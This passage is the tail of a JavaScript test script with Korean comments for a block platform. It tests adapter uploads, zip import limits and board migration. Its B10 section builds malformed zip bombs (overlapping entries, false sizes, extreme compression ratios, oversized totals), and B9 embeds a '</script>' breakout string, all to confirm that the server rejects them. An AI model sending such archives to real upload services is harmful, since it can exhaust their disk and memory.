  // B9 어댑터: 선언 + acora-adapter.js 저장, 보낼 때 SDK 뒤·앱 앞에 끼움, 앱 파일은 그대로. 잘못된 선언 400, 시드 403, AI 초안은 claude 없으면 2번 시도 후 422
  const appHash = () => crypto.createHash('sha256').update(fs.readFileSync(path.join(DIR, 'blocks', zb.id, '1.0.0', 'index.html'))).update(fs.readFileSync(path.join(DIR, 'blocks', zb.id, '1.0.0', 'js', 'app.js'))).digest('hex');
  const hh0 = appHash();
  const ad = await api('PUT', `/api/blocks/${zb.id}/1.0.0/adapter`, { inputs: [{ name: 'setText', title: '글 넣기', schema: { type: 'object', properties: { text: { type: 'string' } }, required: ['text'] } }], outputs: [], script: 'Acora.on("setText", function (p) { show(p.text); }); /* </script> 끊기 시험 */' });
  const served = await (await fetch(`${zbase}/index.html`)).text(), ga = await api('GET', `/api/blocks/${zb.id}/1.0.0/adapter`);
  const iS = served.indexOf('Acora 블록 SDK'), iA = served.indexOf('acora-adapter.js'), iApp = served.indexOf('src="js/app.js"');
  const adBad = await api('PUT', `/api/blocks/${zb.id}/1.0.0/adapter`, { inputs: [{ name: 'a' }, { name: 'a' }], script: '' }), adSeed = await api('PUT', '/api/blocks/acora.card.metrics/1.0.0/adapter', { inputs: [], script: 'x' });
  const adDraft = await api('POST', `/api/blocks/${zb.id}/1.0.0/adapter/draft`, { sentence: '글을 받으면 화면에 보여 줘' });
  const listed = (await api('GET', '/api/blocks')).body.blocks.find((b) => b.id === zb.id);
  log('B9 어댑터 저장·끼움·앱 파일 그대로', ad.status === 200 && fs.existsSync(path.join(DIR, 'blocks', zb.id, '1.0.0', 'acora-adapter.js')) && ad.body.block.adapter === 'acora-adapter.js' && ad.body.block.inputs[0].name === 'setText'
    && iS > 0 && iA > iS && iApp > iA && !/<\/script> 끊기/.test(served) && ga.body.script.includes('show(p.text)') && appHash() === hh0 && listed.editable === true && listed.inputs.length === 1
    && adBad.status === 400 && /중복/.test(adBad.body.reason) && adSeed.status === 403 && adDraft.status === 422 && adDraft.body.calls === 2,
    `${ad.status} ${iS} ${iA} ${iApp} ${adBad.status} ${adSeed.status} ${adDraft.status} ${JSON.stringify(adDraft.body).slice(0, 120)}`);

  // B10 zip 폭탄·디스크 폭탄: 같은 데이터 위치를 가리키는 항목 여러 개 · 저장 방식인데 선언 크기 ≠ 실제 크기 · 비율이 터무니없는 deflate · 실제 크기 합 상한 → 400/413, 패키지 안 남음
  // ents: [{ name, data(Buffer), method, csize?, usize?, loc? (앞 항목 번호를 쓰면 그 위치 공유) }]
  const rawZip = (ents) => {
    const locals = [], cents = [], offs = []; let off = 0;
    for (const e of ents) {
      const nm = Buffer.from(e.name), data = e.data, crc = zlib.crc32(data);
      const cs = e.csize ?? data.length, us = e.usize ?? data.length;
      let at = off;
      if (e.loc === undefined) {
        const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(e.method || 0, 8); lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(cs, 18); lh.writeUInt32LE(us, 22); lh.writeUInt16LE(nm.length, 26);
        locals.push(lh, nm, data); off += 30 + nm.length + data.length;
      } else at = offs[e.loc];
      offs.push(at);
      const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(e.method || 0, 10); ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(cs, 20); ch.writeUInt32LE(us, 24); ch.writeUInt16LE(nm.length, 28); ch.writeUInt32LE(at, 42);
      cents.push(ch, nm);
    }
    const cd = Buffer.concat(cents), end = Buffer.alloc(22); end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(ents.length, 8); end.writeUInt16LE(ents.length, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(off, 16);
    return Buffer.concat([...locals, cd, end]).toString('base64');
  };
  const big = Buffer.alloc(1024 * 1024, 'a'), idxB = Buffer.from('<html><body>x</body></html>');
  const bombs = {
    공유위치: rawZip([{ name: 'index.html', data: idxB }, { name: 'a.js', data: big }, ...Array.from({ length: 30 }, (_, i) => ({ name: `b${i}.js`, data: big, loc: 1 }))]),
    저장크기불일치: rawZip([{ name: 'index.html', data: idxB }, { name: 'a.js', data: big, usize: 0 }]),
    비율폭탄: rawZip([{ name: 'index.html', data: idxB }, { name: 'a.js', data: zlib.deflateRawSync(Buffer.alloc(10 * 1024 * 1024)), method: 8, usize: 10 * 1024 * 1024 }]),
    실제합계초과: (() => { const txt = Buffer.from(Array.from({ length: 1024 * 1024 }, (_, i) => String.fromCharCode(97 + ((i * 7919) ^ (i >> 3)) % 26)).join('')), z = zlib.deflateRawSync(txt);
      return rawZip([{ name: 'index.html', data: idxB }, ...Array.from({ length: 22 }, (_, i) => ({ name: `c${i}.js`, data: z, method: 8, usize: txt.length }))]); })(),
  };
  const blocksBefore = fs.readdirSync(path.join(DIR, 'blocks')).length;
  const br2 = {};
  for (const [k, data] of Object.entries(bombs)) { const r = await api('POST', '/api/blocks/import', { kind: 'zip', name: 'bomb', data }); br2[k] = `${r.status} ${r.body.error}`; }
  const tmpLeft = fs.readdirSync(path.join(DIR, 'blocks')).filter((f) => /tmp/.test(f));
  console.log('zip 폭탄', br2);
  log('B10 zip 폭탄 거부·패키지 안 남음', /^400 INVALID_ZIP/.test(br2.공유위치) && /^400 INVALID_ZIP/.test(br2.저장크기불일치) && /^413 ZIP_RATIO_TOO_HIGH/.test(br2.비율폭탄) && /^413 PACKAGE_TOO_LARGE/.test(br2.실제합계초과)
    && fs.readdirSync(path.join(DIR, 'blocks')).length === blocksBefore && !tmpLeft.length, JSON.stringify(br2));

  // B11 보드 이전 (서버 없이, 가짜 저장소): 깨진 항목 뺌 · 소속·주인 붙임 · 옛 자유 캔버스 그대로 · 두 번째는 저장 안 함 · createCanvas/listCanvases (앱 도구용)
  {
    let mem = { version: 1, people: [{ handle: '@나' }, { handle: '@동료' }], agents: [{ id: 'AG-mate', name: '동료agent', owner: '@동료' }, null],
      canvases: [{ id: 'CV-free', name: 'free', nodes: [] }, { id: 'CV-old', name: 'old', mode: 'grid', nodes: [] }, { id: 'CV-mate', name: 'm', mode: 'grid', nodes: [], agentId: 'AG-mate' },
        { id: 'CV-lost', name: 'l', mode: 'grid', nodes: [], owner: '@동료', agentId: 'AG-gone' }, { id: 'CV-bad', name: 'b', mode: 'grid', nodes: 'x' }, null, 5, { mode: 'grid', name: 'noid' }, [1]] };
    let writes = 0;
    const mb = createBlocks({ loadDomainStore: async () => mem, broadcastSse: () => {}, dataDir: path.join(DIR, 'inproc'),
      mutateDomain: async (fn) => { const dd = structuredClone(mem), result = await fn(dd); dd.version++; mem = dd; writes++; return { domain: dd, result }; } });
    const r1 = await mb.migrateCanvases(), w1 = writes, r2 = await mb.migrateCanvases();
    const cv = (id) => mem.canvases.find((c) => c.id === id), ag = (id) => mem.agents.find((a) => a && a.id === id);
    const nc = await mb.createCanvas({ name: '도구 보드', nodes: [{ id: 'm', kind: 'memo' }, { id: 'd', kind: 'dash', x: 30, w: 99 }] });
    const bad = await mb.createCanvas({ agentId: 'AG-mate' }).then(() => 'none', (e) => `${e.statusCode} ${e.message}`);
    const lm = await mb.listCanvases({ agentId: 'AG-mate' }), lme = await mb.listCanvases({ owner: '@나' });
    log('B11 보드 이전·createCanvas·listCanvases', r1.dropped.length === 4 && mem.canvases.length === 6 && JSON.stringify(cv('CV-free')) === '{"id":"CV-free","name":"free","nodes":[]}'
      && cv('CV-old').owner === '@나' && ag(cv('CV-old').agentId)?.name === '기본agent' && ag(cv('CV-old').agentId).autoDefault === true
      && cv('CV-mate').owner === '@동료' && cv('CV-mate').agentId === 'AG-mate' && ag(cv('CV-lost').agentId)?.owner === '@동료' && Array.isArray(cv('CV-bad').nodes)
      && w1 === 1 && writes === 2 && r2.moved.length === 0
      && nc.owner === '@나' && nc.agentId === cv('CV-old').agentId && nc.nodes.length === 1 && nc.nodes[0].w === 12 && bad === '403 NOT_AGENT_OWNER'
      && lm.map((c) => c.id).join() === 'CV-mate' && lme.every((c) => c.owner === '@나') && !lme.some((c) => c.id === 'CV-free'),
      `${JSON.stringify(r1).slice(0, 200)} writes ${w1}/${writes} ${bad}`);
  }
} catch (e) {
  log('ERROR', false, e.stack);
} finally {
  try { execSync(`taskkill /pid ${srv.pid} /T /F`, { stdio: 'ignore' }); } catch {}
  const pass = results.filter((r) => r.ok).length;
  console.log(`\n${pass}/${results.length} 통과`);
  if (pass !== results.length && srvLog) console.log('[srv]', srvLog.slice(-1500));
  process.exit(pass === results.length ? 0 : 1);
}
